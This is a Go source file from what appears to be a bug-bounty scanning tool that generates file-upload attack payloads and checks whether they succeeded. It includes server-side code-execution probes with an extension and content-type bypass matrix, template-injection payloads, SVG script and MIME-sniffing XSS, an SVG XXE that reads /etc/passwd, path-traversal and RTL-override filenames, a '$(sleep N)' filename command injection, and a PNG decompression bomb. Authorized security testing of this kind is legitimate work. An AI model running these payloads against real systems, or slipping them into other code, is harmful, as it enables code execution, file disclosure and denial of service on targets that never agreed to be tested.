package uploadtest

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"hash/crc32"
	gohtml "html"
	"image"
	"image/color"
	"image/gif"
	"image/png"
	"net/url"
	"path"
	"strings"

	"bbtool/internal/httpcheck"
)

// looksLikeUnexecutedSource reports whether respBody still contains the
// raw source delimiter for the uploaded file's language -- checked
// against both the body as-is and its HTML-entity-unescaped form, so a
// "preview my uploaded file" page that HTML-escapes the source for safe
// display (turning "<?php" into "&lt;?php") can't fool the executed()
// checks below into reading a merely-served, never-executed file as
// proof of real code execution. Found live (2026-09-23 audit): all four
// server-execution checks in this file only ever checked the raw,
// unescaped delimiter, the same false-positive class the PHP entry's
// own comment already describes being fixed for once before (raw
// delimiter only, no escaped-form awareness).
func looksLikeUnexecutedSource(respBody, delimiter string) bool {
	if strings.Contains(respBody, delimiter) {
		return true
	}
	return strings.Contains(gohtml.UnescapeString(respBody), delimiter)
}

// execExtensionsByTech maps a fingerprinted tech tag to the
// server-executable extensions worth targeting for that stack, and the
// PoC content generator for that language. Only stacks where a single
// interpreted file can prove execution (echo a marker, no compile step)
// are covered; execExtensionsByTech intentionally mirrors the extension
// lists on HackTricks' file-upload page, trimmed to the ones still
// commonly enabled.
var execExtensionsByTech = map[string]struct {
	extensions []string
	content    func(marker string) []byte
	// executed decides whether respBody shows the payload was
	// interpreted (marker present, without the raw source delimiter
	// that would mean it was served as static/unexecuted text).
	executed func(respBody, marker string) bool
	// weakExecutionCheck marks a tech whose executed() has a
	// marker-INDEPENDENT branch -- PHP's "PHP Version" alone, present in
	// ANY real phpinfo() output regardless of which upload triggered it.
	// Found via a dedicated false-positive audit (2026-09-24, before this
	// project's first live bug-bounty use), the same audit that added
	// payload.weakLocationCorroborationUnsafe for svgXXEPayload/
	// eicarPayload: an existing, unrelated page already on the target
	// (a real phpinfo.php debug file left exposed, a hosting control
	// panel, a "PHP Version 8.1 required" system-requirements notice)
	// could satisfy this branch with ZERO relation to the actual upload,
	// and resolveUploadedFile's weaker location tiers (recency/page-
	// stability alone, no content check) could hand back exactly such an
	// unrelated URL. Every other tech's executed() here always requires
	// the marker, so only PHP needs this.
	weakExecutionCheck bool
}{
	"PHP": {
		extensions: []string{"php", "php3", "php4", "php5", "php7", "phtml", "pht", "phar", "inc"},
		content: func(marker string) []byte {
			return []byte(fmt.Sprintf("<?php echo 'BBTOOL_UPLOAD_TEST_%s'; phpinfo(); ?>", marker))
		},
		executed: func(respBody, marker string) bool {
			// "PHP Version" only ever appears in real phpinfo() output,
			// so it's sufficient alone. The marker-only branch, unlike
			// this, MUST also rule out the raw, unexecuted source (a
			// server that stores and serves the file back as inert
			// static content -- the normal, safe case for e.g. a
			// document/avatar upload that blocks execution -- still
			// contains "BBTOOL_UPLOAD_TEST_<marker>" verbatim in that
			// raw source) -- same guard the ASP.NET/JSP entries below
			// already have via "<%", missing here until found live.
			return strings.Contains(respBody, "PHP Version") ||
				(strings.Contains(respBody, "BBTOOL_UPLOAD_TEST_"+marker) && !looksLikeUnexecutedSource(respBody, "<?php"))
		},
		weakExecutionCheck: true,
	},
	"ASP.NET": {
		extensions: []string{"asp", "aspx", "cer", "asa", "ashx"},
		// Classic ASP <% %> syntax: simpler and more universally
		// interpretable across legacy IIS setups than an ASPX Web
		// Forms page, which normally needs a compiled @Page directive
		// to render as more than static text. Built with concatenation,
		// not fmt.Sprintf, so the literal "%>" needs no verb-escaping.
		content: func(marker string) []byte {
			return []byte(`<% Response.Write("BBTOOL_UPLOAD_TEST_` + marker + `") %>`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "<%")
		},
	},
	"Microsoft IIS": {
		extensions: []string{"asp", "aspx", "cer", "asa"},
		content: func(marker string) []byte {
			return []byte(`<% Response.Write("BBTOOL_UPLOAD_TEST_` + marker + `") %>`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "<%")
		},
	},
	"Java (Servlet container)": {
		extensions: []string{"jsp", "jspx"},
		content: func(marker string) []byte {
			return []byte(`<% out.println("BBTOOL_UPLOAD_TEST_` + marker + `"); %>`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "<%")
		},
	},
	"Apache Tomcat": {
		extensions: []string{"jsp", "jspx"},
		content: func(marker string) []byte {
			return []byte(`<% out.println("BBTOOL_UPLOAD_TEST_` + marker + `"); %>`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "<%")
		},
	},
	// EJS/Pug: Node.js/Express has no PHP/JSP/ASP-style "any file with
	// this extension dropped in the webroot is auto-executed by the
	// server" behavior -- Node only ever runs JS via require()/import or
	// an app explicitly executing it. The genuine, well-documented
	// real-world Node file-upload-to-code-execution vector instead runs
	// through an app that later RENDERS an uploaded file AS A TEMPLATE
	// (an uploaded invoice/report/email template, a themeable upload
	// feature, ...) via a template engine -- both EJS's `<%= %>` and
	// Pug's `tag= expr` syntax evaluate arbitrary JS during rendering,
	// the same underlying primitive documented in PortSwigger's SSTI
	// research and numerous real EJS/Pug SSTI-to-RCE writeups.
	// Handlebars is deliberately NOT covered here: unlike EJS/Pug it's
	// intentionally "logic-less" by design (no arithmetic/expression
	// evaluation in {{ }} without app-specific custom helpers), so there
	// is no generic, zero-configuration payload that reliably proves
	// execution the way computing a fresh value does for EJS/Pug --
	// real Handlebars RCE needs the much more specific __proto__
	// prototype-pollution gadget chain, out of scope for a generic
	// upload prober. Proof of execution is a value the template engine
	// must COMPUTE (Date.now(), a server-side timestamp), not a static
	// echo -- if the server merely stores and serves the file back
	// unexecuted, the raw, unevaluated template syntax (and the literal
	// marker inside it) is what looksLikeUnexecutedSource's delimiter
	// check catches.
	"EJS": {
		extensions: []string{"ejs"},
		content: func(marker string) []byte {
			return []byte(`<%= "BBTOOL_UPLOAD_TEST_` + marker + `_" + Date.now() %>`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker + "_"
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "<%=")
		},
	},
	"Pug": {
		extensions: []string{"pug", "jade"},
		content: func(marker string) []byte {
			return []byte(`p= "BBTOOL_UPLOAD_TEST_` + marker + `_" + Date.now()`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker + "_"
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, `p= "BBTOOL_UPLOAD_TEST_`)
		},
	},
	// ERB/Jinja2 added 2026-10-23 (a project self-audit fork review):
	// Ruby/Rails/Sinatra and Python/Django/Flask have NO PHP/JSP/ASP-
	// style "any file with this extension dropped in the webroot is
	// auto-executed" behavior either (same reasoning EJS/Pug's own doc
	// comment above already gives for Node.js) -- the genuine, well-
	// documented real-world vector for both is instead an app that
	// later RENDERS an uploaded file AS A TEMPLATE (a custom email/
	// report/invoice template feature) via ERB (Ruby's built-in
	// templating, used directly or via Rails' `render inline:`) or
	// Jinja2 (Flask's default template engine; also an optional Django
	// backend, though Django's OWN default template language has a
	// more restricted expression syntax than Jinja2's and may not
	// render this exact payload -- best-effort, same honest scoping
	// as every other entry here).
	"ERB (Ruby)": {
		extensions: []string{"erb"},
		content: func(marker string) []byte {
			return []byte(`<%= "BBTOOL_UPLOAD_TEST_` + marker + `_" + Time.now.to_i.to_s %>`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker + "_"
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "<%=")
		},
	},
	"Jinja2 (Python)": {
		extensions: []string{"jinja", "jinja2", "j2"},
		content: func(marker string) []byte {
			return []byte(`{{ "BBTOOL_UPLOAD_TEST_` + marker + `" }}`)
		},
		executed: func(respBody, marker string) bool {
			m := "BBTOOL_UPLOAD_TEST_" + marker
			return strings.Contains(respBody, m) && !looksLikeUnexecutedSource(respBody, "{{")
		},
	},
}

// techAliases maps a fingerprinted tech tag to the internal
// execExtensionsByTech key(s) it should actually be tested with.
// execExtensionsByTech itself only holds one entry per underlying
// execution ENGINE (PHP, ASP.NET/IIS, a Java servlet container, EJS,
// Pug) -- but webenum's own header/cookie fingerprint() and, far more
// broadly, webanalyze's real Wappalyzer technology database can report
// dozens of distinct, specifically-named frameworks/CMSs/app-servers
// that all run on top of one of those same engines. Generalizes the
// single WordPress-always-runs-on-PHP special case this map replaces
// (WordPress is still here, unchanged) to every other well-known,
// unambiguous, single-language framework/CMS/app-server name -- each
// mapping only asserts a real, well-known fact about that specific
// named platform (Laravel is PHP, Spring is Java, Umbraco is ASP.NET,
// ...), the same category of inference the WordPress case already
// made, not a guess about an unrecognized or ambiguous tag. A tech tag
// that already matches an execExtensionsByTech key verbatim (e.g. the
// bare "PHP"/"ASP.NET"/"Apache Tomcat" tags webenum's own
// fingerprint() emits) needs no alias entry -- payloadsFor falls back
// to using it directly.
var techAliases = map[string][]string{
	"WordPress":      {"PHP"},
	"Laravel":        {"PHP"},
	"Symfony":        {"PHP"},
	"CodeIgniter":    {"PHP"},
	"CakePHP":        {"PHP"},
	"Zend Framework": {"PHP"},
	"Yii":            {"PHP"},
	"Drupal":         {"PHP"},
	"Joomla":         {"PHP"},
	"Magento":        {"PHP"},
	"PrestaShop":     {"PHP"},
	"OpenCart":       {"PHP"},
	"Moodle":         {"PHP"},
	"MediaWiki":      {"PHP"},
	"phpBB":          {"PHP"},
	"Craft CMS":      {"PHP"},
	"Shopware":       {"PHP"},

	"Spring":      {"Java (Servlet container)"},
	"Spring Boot": {"Java (Servlet container)"},
	"Struts":      {"Java (Servlet container)"},
	"JSF":         {"Java (Servlet container)"},
	"Play":        {"Java (Servlet container)"},
	"Grails":      {"Java (Servlet container)"},
	"JBoss":       {"Java (Servlet container)"},
	"WildFly":     {"Java (Servlet container)"},
	"WebLogic":    {"Java (Servlet container)"},
	"WebSphere":   {"Java (Servlet container)"},
	"GlassFish":   {"Java (Servlet container)"},
	"Jetty":       {"Java (Servlet container)"},
	"Java":        {"Java (Servlet container)"},

	".NET":           {"ASP.NET"},
	"ASP.NET Core":   {"ASP.NET"},
	"Kestrel (.NET)": {"ASP.NET"},
	"Umbraco CMS":    {"ASP.NET"},
	"Sitecore":       {"ASP.NET"},
	"DotNetNuke":     {"ASP.NET"},
	"Kentico":        {"ASP.NET"},

	"Node.js":           {"EJS", "Pug"},
	"Express":           {"EJS", "Pug"},
	"Express (Node.js)": {"EJS", "Pug"},
	"Next.js":           {"EJS", "Pug"},
	"Koa":               {"EJS", "Pug"},
	"Fastify":           {"EJS", "Pug"},
	"NestJS":            {"EJS", "Pug"},
	"Sails.js":          {"EJS", "Pug"},
	"Hapi":              {"EJS", "Pug"},
	"AdonisJs":          {"EJS", "Pug"},

	"Ruby on Rails": {"ERB (Ruby)"},
	"Rails":         {"ERB (Ruby)"},
	"Sinatra":       {"ERB (Ruby)"},
	"Ruby":          {"ERB (Ruby)"},

	"Flask":   {"Jinja2 (Python)"},
	"FastAPI": {"Jinja2 (Python)"},
	"Python":  {"Jinja2 (Python)"},
}

// pngMagicBytes/gifMagicBytes/jpegMagicBytes are real file signatures,
// used to test whether a validator only sniffs the first bytes (magic
// number check) while an interpreter further down the line still
// executes the rest of the file's content.
var pngMagicBytes = []byte("\x89PNG\r\n\x1a\n")

// execPayloadSet builds the full HackTricks-style extension/content-
// type/magic-byte bypass matrix for one detected executable-language
// tech tag: the plain payload, case variation, double extensions in
// both orders, trailing dot/space, null-byte/CRLF/junk-data suffixes
// before a trailing image extension, an NTFS ADS variant, a spoofed
// Content-Type, and a magic-byte-prefixed variant. Every filename
// variant reuses the same marker so classify only needs to check for
// that one string.
func execPayloadSet(techName string, spec struct {
	extensions         []string
	content            func(marker string) []byte
	executed           func(respBody, marker string) bool
	weakExecutionCheck bool
}, marker string) []payload {
	if len(spec.extensions) == 0 {
		return nil
	}
	content := spec.content(marker)
	classify := func(respBody, _ string) (bool, string) {
		if spec.executed(respBody, marker) {
			return true, fmt.Sprintf("the uploaded %s file executed when fetched (marker output present in the response)", techName)
		}
		return false, ""
	}
	sevExecuted := SeverityHigh

	mk := func(category, filename string, ct string, body []byte) payload {
		return payload{
			category:                        category,
			filename:                        filename,
			contentType:                     ct,
			content:                         body,
			classify:                        classify,
			severity:                        sevExecuted,
			marker:                          marker,
			weakLocationCorroborationUnsafe: spec.weakExecutionCheck,
		}
	}

	base := "bbtool-test-" + marker
	var out []payload
	// Every extension in one tech's own list shares the exact same
	// interpreter syntax (PHP's php3/php4/php5/php7/phtml/pht/phar/inc
	// all run as <?php ... ?>, ASP.NET's asp/aspx/cer/asa/ashx all run
	// as <% %>, JSP's jsp/jspx both run as <% %>, Pug's pug/jade share
	// Pug syntax, ...) -- so the cheap, highest-signal "plain"/"case
	// variation" categories are tried against ALL of them, not just the
	// first. A blacklist that blocks ".php" but forgets ".phtml"/".pht"
	// is exactly the real-world bypass HackTricks documents these
	// extra extensions for. Found live (2026-09-28 audit): this used to
	// build every filename from spec.extensions[0] alone, so every
	// extension after the first in every tech's list was pure dead
	// documentation, never actually uploaded.
	for _, ext := range spec.extensions {
		out = append(out,
			mk("extension-bypass: plain ."+ext, base+"."+ext, "text/plain", content),
			mk("extension-bypass: case variation ."+ext, base+"."+randomCase(ext), "text/plain", content),
		)
	}

	// The heavier bypass matrix (double extension, trailing dot/space,
	// null-byte/CRLF/junk suffix, NTFS ADS, content-type/magic-byte
	// spoofing) stays keyed to the primary extension only, so the
	// per-form request count doesn't multiply by the full extension-list
	// length on top of the category count above as well.
	ext := spec.extensions[0]
	out = append(out,
		mk("extension-bypass: double extension (valid before)", base+".jpg."+ext, "text/plain", content),
		mk("extension-bypass: double extension (valid after)", base+"."+ext+".jpg", "text/plain", content),
		mk("extension-bypass: trailing dot", base+"."+ext+".", "text/plain", content),
		mk("extension-bypass: trailing space", base+"."+ext+" ", "text/plain", content),
		mk("extension-bypass: null-byte suffix", base+"."+ext+"%00.jpg", "text/plain", content),
		mk("extension-bypass: CRLF suffix", base+"."+ext+"%0d%0a.jpg", "text/plain", content),
		mk("extension-bypass: junk-data suffix", base+"."+ext+"Junk123jpg", "text/plain", content),
		mk("extension-bypass: NTFS alternate data stream", base+"."+ext+"::$data", "text/plain", content),
		mk("content-type spoofing", base+"."+ext, "image/png", content),
		mk("magic-byte prefixing", base+"."+ext, "image/png", append(append([]byte{}, pngMagicBytes...), content...)),
	)
	return out
}

func randomCase(s string) string {
	var b strings.Builder
	for i, r := range s {
		if i%2 == 0 {
			b.WriteRune(toUpperRune(r))
		} else {
			b.WriteRune(r)
		}
	}
	return b.String()
}

func toUpperRune(r rune) rune {
	if r >= 'a' && r <= 'z' {
		return r - ('a' - 'A')
	}
	return r
}

// svgPayload returns a generic (stack-agnostic) SVG containing a script
// with a unique marker. Confirming actual execution needs a browser to
// render it, which this package doesn't drive -- so this is reported at
// medium confidence when the marker survives unsanitized and the file
// is served with a renderable content-type, not treated as a definitive
// exploit like a confirmed server-side execution.
func svgPayload(marker string) payload {
	content := []byte(fmt.Sprintf(
		`<svg xmlns="http://www.w3.org/2000/svg" onload="/*BBTOOL_UPLOAD_TEST_%s*/"><script>/*BBTOOL_UPLOAD_TEST_%s*/alert('BBTOOL_UPLOAD_TEST_%s')</script></svg>`,
		marker, marker, marker))
	return payload{
		category:    "polyglot: SVG script payload",
		filename:    "bbtool-test-" + marker + ".svg",
		contentType: "image/svg+xml",
		content:     content,
		severity:    SeverityMedium,
		marker:      marker,
		classify: func(respBody, respContentType string) (bool, string) {
			markerStr := "BBTOOL_UPLOAD_TEST_" + marker
			survivedUnsanitized := strings.Contains(respBody, markerStr) && strings.Contains(respBody, "<script>")
			renderable := strings.Contains(strings.ToLower(respContentType), "svg") ||
				strings.Contains(strings.ToLower(respContentType), "xml") ||
				strings.Contains(strings.ToLower(respContentType), "html")
			if survivedUnsanitized && renderable {
				return true, fmt.Sprintf("the uploaded SVG's <script> survived unsanitized and was served as %s -- "+
					"likely stored XSS if a victim opens/embeds the file directly (unconfirmed without a real browser render)", respContentType)
			}
			return false, ""
		},
	}
}

// mimeSniffPayload uploads content that is actually HTML (containing a
// <script> with a unique marker) under a "safe" filename extension and
// a "safe" declared Content-Type (text/plain) -- neither of which a
// naive upload validator that only checks the extension/declared
// Content-Type would reject. The risk this targets is specifically
// BROWSER MIME-SNIFFING: a server that serves the stored file back
// with that same declared-safe Content-Type but WITHOUT the
// X-Content-Type-Options: nosniff response header leaves some browsers
// free to sniff the ACTUAL byte content and render it as HTML anyway
// (top-level navigation to the file, or an <iframe>/<object> embedding
// it), executing the embedded script despite the extension/
// Content-Type both looking harmless. This is a genuinely different
// gap from svgPayload/filenameXSSPayload above: those two require the
// server to ALREADY be serving the file back with an HTML/XML/SVG
// Content-Type; this one targets the case where the server does
// exactly the "safe" thing on Content-Type but still leaves the
// sniffing door open by omitting nosniff.
func mimeSniffPayload(marker string) payload {
	content := []byte(fmt.Sprintf(
		`<html><body><script>document.title='BBTOOL_UPLOAD_TEST_%s'</script></body></html>`, marker))
	return payload{
		category:       "MIME-sniffing (missing X-Content-Type-Options: nosniff on non-HTML-declared upload)",
		filename:       "bbtool-test-" + marker + ".txt",
		contentType:    "text/plain",
		content:        content,
		severity:       SeverityMedium,
		mimeSniffBased: true,
		marker:         marker,
	}
}

// svgXXEPayload uploads a valid SVG (SVG is XML) whose DOCTYPE declares
// an external entity reading /etc/passwd, referenced inside a visible
// <text> element. SVG uploads are commonly re-parsed server-side --
// thumbnail generation, dimension reading, re-rasterization -- often
// with the same general-purpose XML parser used everywhere else in
// the stack, external entity resolution included if it hasn't been
// explicitly disabled. If the server's processing pipeline resolves
// the entity and the fetched-back file (or a converted derivative
// served back at the same URL) contains its real, unmistakable
// content, that's confirmed XXE via file upload -- a genuinely
// different delivery path from the standalone xxe package's direct
// XML POST, matching real reports like HackerOne #897244 ("XXE
// Injection through SVG image upload leads to SSRF") and #836877
// (XXE via JPEG XMP metadata, the same underlying idea via a
// different embedded-XML carrier format this doesn't attempt to
// replicate).
func svgXXEPayload(marker string) payload {
	content := []byte(`<?xml version="1.0" standalone="yes"?>` +
		`<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` +
		`<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><text x="10" y="20">&xxe;</text></svg>`)
	return payload{
		category:                        "XML External Entity (XXE) via SVG file upload",
		filename:                        "bbtool-test-" + marker + ".svg",
		contentType:                     "image/svg+xml",
		content:                         content,
		severity:                        SeverityCritical,
		marker:                          marker,
		weakLocationCorroborationUnsafe: true,
		classify: func(respBody, _ string) (bool, string) {
			if httpcheck.LooksLikeLinuxPasswdFile(respBody) {
				return true, "the uploaded SVG's external entity (DOCTYPE SYSTEM \"file:///etc/passwd\") was resolved -- " +
					"its real content appears in the fetched-back file, confirming the server's SVG/XML processing " +
					"pipeline parses external entities. An attacker can read arbitrary local files the server process " +
					"can access, or make the server issue its own outbound requests, via any endpoint that accepts an " +
					"SVG (or other XML-based) file upload."
			}
			return false, ""
		},
	}
}

// pathTraversalPayload tests whether the filename field itself is used
// unsanitized to build the destination path. This is observational: if
// the traversal succeeds, the file usually lands outside anywhere this
// package can verify by URL, so acceptance without rejection is
// reported at low confidence rather than claimed as confirmed.
func pathTraversalPayload(marker string) payload {
	return payload{
		category:           "path traversal via filename",
		filename:           "../../../../tmp/bbtool-test-" + marker + ".txt",
		contentType:        "text/plain",
		content:            []byte("BBTOOL_UPLOAD_TEST_" + marker),
		severity:           SeverityLow,
		observationalTitle: "Upload accepted a path-traversal filename without rejection",
		observationalDesc: "The server accepted a filename containing \"../\" sequences without rejecting the request. " +
			"This may indicate the filename field is used unsanitized to build the destination path (a path-traversal " +
			"write), but the resulting location can't be confirmed by URL from here -- verify manually where the file landed.",
	}
}

// specialFilenamePayloads tests filenames HackTricks documents as
// tripping up naive validators or filesystem-specific edge cases:
// current/parent-directory names, a Windows-reserved device name, and
// filesystem-invalid characters. Also observational -- acceptance
// without rejection is the signal, not a confirmed exploit.
func specialFilenamePayloads(marker string) []payload {
	names := []string{".", "..", "con", "prn", "aux", `test|file<>.txt`}
	out := make([]payload, 0, len(names))
	for _, name := range names {
		out = append(out, payload{
			category:           "special/reserved filename",
			filename:           name,
			contentType:        "text/plain",
			content:            []byte("BBTOOL_UPLOAD_TEST_" + marker),
			severity:           SeverityLow,
			observationalTitle: fmt.Sprintf("Upload accepted an unusual filename (%q) without rejection", name),
			observationalDesc: fmt.Sprintf("The server accepted the filename %q (a reserved/special name on some "+
				"filesystems, or one HackTricks documents as tripping up naive validators) without rejecting the "+
				"request. Depending on the platform/filesystem, this can overwrite an existing file, create a "+
				"file that's hard to remove, or reveal a directory's structure. Verify manually.", name),
		})
	}
	return out
}

// rtlOverrideFilenamePayload tests whether the Unicode RIGHT-TO-LEFT
// OVERRIDE control character (U+202E) survives into the stored
// filename unstripped. RLO reverses the VISUAL display order of every
// character that follows it -- so a filename whose real bytes are
// "file" + U+202E + "cod.exe" DISPLAYS as "file" + "exe.doc" (the
// "cod.exe" after the override renders reversed) to a human reviewing
// an upload list, or a naive filename-rendering UI, while the bytes on
// disk (and whatever extension-based logic runs server-side) are still
// the real, un-reversed ".exe" file. Root cause: the upload validator/
// filename sanitizer doesn't strip Unicode bidi control characters
// before accepting the filename. Same "acceptance without rejection is
// the signal" honesty as specialFilenamePayloads/pathTraversalPayload
// above -- this package has no way to render the stored filename in a
// real UI to confirm the visual deception directly, only that the
// dangerous raw bytes made it through unstripped.
func rtlOverrideFilenamePayload(marker string) payload {
	// rtlOverride is built from its numeric code point (0x202E), not a
	// literal or escaped character in source, so this file itself never
	// visually scrambles in an editor/terminal that renders bidi
	// control characters.
	rtlOverride := string(rune(0x202E))
	// Reversed "cod.exe" reads "exe.doc" -- disguising a real .exe as
	// what looks like a harmless .doc to anyone trusting the displayed
	// name. marker is placed BEFORE the override so the upload is still
	// uniquely identifiable/traceable even though everything after the
	// override displays reversed.
	filename := "bbtool-test-" + marker + rtlOverride + "cod.exe"
	return payload{
		category:           "RTL Unicode-override filename bypass",
		filename:           filename,
		contentType:        "text/plain",
		content:            []byte("BBTOOL_UPLOAD_TEST_" + marker),
		severity:           SeverityMedium,
		observationalTitle: "Upload accepted a filename containing a Unicode RTL-override character without stripping it",
		observationalDesc: "The filename contains the Unicode RIGHT-TO-LEFT OVERRIDE control character (U+202E), " +
			"which reverses the VISUAL display order of every character after it -- a real \"...cod.exe\" file can be " +
			"made to DISPLAY as \"...exe.doc\" to anyone reviewing an upload list, a filename-rendering UI, or a manual " +
			"approval workflow, while the actual bytes/extension the server acts on are unchanged. The server accepted " +
			"this filename without stripping the override character or rejecting the upload. Verify manually how the " +
			"stored filename actually renders in this application's own UI.",
	}
}

// filenameXSSPayload tests whether the filename is reflected verbatim
// (unescaped) in the immediate upload response -- e.g. an "uploaded:
// <filename>" confirmation message -- which is a confirmable, real
// reflected XSS, unlike the harder-to-verify stored-file cases above.
func filenameXSSPayload(marker string) payload {
	xssMarker := fmt.Sprintf(`"'><svg onload=alert(%s)>`, marker)
	return payload{
		category:               "filename-based reflected XSS",
		filename:               "bbtool-" + xssMarker + ".txt",
		contentType:            "text/plain",
		content:                []byte("test"),
		severity:               SeverityHigh,
		checkImmediateResponse: true,
		classify: func(respBody, respContentType string) (bool, string) {
			// Same Content-Type guard svgPayload above already applies:
			// a bare substring match alone isn't proof of reflected XSS
			// if the response is never rendered as HTML -- a JSON API
			// echoing the filename back in a structured confirmation
			// payload (`{"filename":"...","status":"ok"}`) would
			// otherwise "confirm" XSS that can never actually execute
			// in a browser.
			renderable := strings.Contains(strings.ToLower(respContentType), "html") ||
				strings.Contains(strings.ToLower(respContentType), "xml") ||
				strings.Contains(strings.ToLower(respContentType), "svg")
			if strings.Contains(respBody, xssMarker) && renderable {
				return true, "the filename was reflected verbatim, unescaped, in the immediate upload response (" + respContentType + ") -- confirmed reflected XSS via the filename field"
			}
			return false, ""
		},
	}
}

// filenameTimingInjectionPayload tests whether the filename is passed
// unsanitized into a shell command (common when a server shells out to
// an external tool -- ImageMagick, ffmpeg, antivirus scanners -- naming
// the argument after the uploaded filename) using a blind, timing-based
// command injection probe. Confirmed via filenameTimingProbeWithParams'
// own three-round proportional-scaling discipline (two independent
// baseline samples must agree; the requested sleep must reproduce AND
// scale proportionally across a 2x and a 5x round) -- the same bar
// internal/modules/cmdinjection's own timing-based blind command
// injection check already holds itself to, so this carries the exact
// same SeverityCritical once genuinely confirmed (Exploited=true);
// every OTHER outcome (inconclusive, too-volatile-to-test) already
// reports its own honest SeverityInfo regardless of this field.
func filenameTimingInjectionPayload(marker string, delaySeconds int) payload {
	return payload{
		category:         "filename-based blind command injection (timing)",
		filename:         fmt.Sprintf("bbtool-test-$(sleep %d)-%s.txt", delaySeconds, marker),
		contentType:      "text/plain",
		content:          []byte("BBTOOL_UPLOAD_TEST_" + marker),
		severity:         SeverityCritical,
		timingBased:      true,
		expectedDelaySec: delaySeconds,
	}
}

// benignTimingBaseline is the control upload used to measure normal
// response time before judging a timing-based payload's delta.
func benignTimingBaseline(marker string) payload {
	return payload{
		category:    "timing baseline (not reported)",
		filename:    "bbtool-baseline-" + marker + ".txt",
		contentType: "text/plain",
		content:     []byte("BBTOOL_UPLOAD_TEST_" + marker),
	}
}

// eicarPayload uploads the industry-standard EICAR antivirus test
// string (not real malware -- every AV product recognizes this exact
// byte sequence by design for testing purposes) to check whether
// uploads are scanned for malware at all.
const eicarContent = `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`

func eicarPayload(marker string) payload {
	return payload{
		category:                        "antivirus/malware-scanning check (EICAR)",
		filename:                        "eicar-test-" + marker + ".txt",
		contentType:                     "text/plain",
		content:                         []byte(eicarContent),
		severity:                        SeverityInfo,
		isEicar:                         true,
		marker:                          marker,
		weakLocationCorroborationUnsafe: true,
	}
}

// realImageDim/bombImageDim are the honest vs. declared dimensions
// craftHugeDimensionPNG uses -- see that function's doc comment for why
// 8000 (not the theoretical ~65535 max) was deliberately chosen.
const (
	realImageDim = 16
	bombImageDim = 8000
)

// craftHugeDimensionPNG builds a REAL, spec-valid PNG (correct CRC32,
// decodes fine in any conformant decoder) whose actual pixel data is a
// tiny realDim x realDim uniform-color image, but whose IHDR chunk
// DECLARES fakeDim x fakeDim instead -- the "pixel flood"/"PNG
// compression bomb" technique (HackerOne #390/#454): some image-
// processing libraries (older ImageMagick, GD, etc.) allocate a buffer
// sized from the DECLARED dimensions before validating it against the
// actual compressed data length, so a file that's tiny on disk can
// still force an allocation proportional to fakeDim*fakeDim*4 bytes.
// Deliberately encodes the real pixel data at a genuinely tiny
// resolution (realImageDim) rather than allocating an actual
// fakeImageDim x fakeImageDim image.NRGBA buffer in THIS process just
// to build the test payload -- that would cost bbtool's own process
// real memory (fakeImageDim=8000 -> ~256MB) for every single upload
// form tested, which is wasteful and unnecessary since only the IHDR
// chunk's declared numbers need to be large, not the real pixel data
// bbtool itself has to hold in memory to build the file. fakeDim=8000
// (not the theoretical ~65535 max, ~17GB decompressed) is a deliberate,
// conservative choice so even a genuinely vulnerable real target
// experiences a meaningful but not catastrophic memory spike (~256MB)
// if this check ever runs against one.
func craftHugeDimensionPNG(realDim, fakeDim int) []byte {
	img := image.NewNRGBA(image.Rect(0, 0, realDim, realDim))
	uniform := color.NRGBA{R: 10, G: 10, B: 10, A: 255} // uniform color: maximally DEFLATE-compressible, keeps the real file tiny
	for y := 0; y < realDim; y++ {
		for x := 0; x < realDim; x++ {
			img.SetNRGBA(x, y, uniform)
		}
	}
	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		return nil
	}
	b := buf.Bytes()

	// PNG layout: 8-byte signature, then the IHDR chunk: 4-byte length
	// (=13, fixed), 4-byte type "IHDR", 13 bytes of data (4-byte width,
	// 4-byte height, then bit depth/color type/compression/filter/
	// interlace, 1 byte each), then a 4-byte CRC32 over the type+data
	// (17 bytes). Overwriting ONLY the width/height fields and
	// recomputing that CRC produces a real, valid PNG that just claims
	// different dimensions than its actual pixel data supports.
	const (
		widthOff  = 16
		heightOff = 20
		crcOff    = 29
		crcSpan   = 17 // "IHDR" (4 bytes) + 13 data bytes
	)
	if len(b) < crcOff+4 {
		return b // conformant encoder output is always larger than this; defensive only
	}
	binary.BigEndian.PutUint32(b[widthOff:], uint32(fakeDim))
	binary.BigEndian.PutUint32(b[heightOff:], uint32(fakeDim))
	newCRC := crc32.ChecksumIEEE(b[widthOff-4 : crcOff]) // b[12:29] == "IHDR" + the 13 (now-patched) data bytes
	binary.BigEndian.PutUint32(b[crcOff:], newCRC)
	return b
}

// pngDimensionBombPayload builds the PNG huge-dimensions bomb (see
// craftHugeDimensionPNG) as an upload payload. Covers BOTH "pixel
// flood" (HackerOne #390) and "PNG compression DoS" (#454) -- the same
// root cause (huge declared dimensions, tiny real compressed size)
// described two different ways across two old reports, so this is
// deliberately ONE payload/detector, not two.
func pngDimensionBombPayload(marker string) payload {
	return payload{
		category:       "image decompression bomb (PNG huge declared dimensions)",
		filename:       "bbtool-test-" + marker + ".png",
		contentType:    "image/png",
		content:        craftHugeDimensionPNG(realImageDim, bombImageDim),
		severity:       SeverityMedium,
		bombBased:      true,
		controlPayload: func(m string) payload { return benignControlPNG(m, realImageDim) },
	}
}

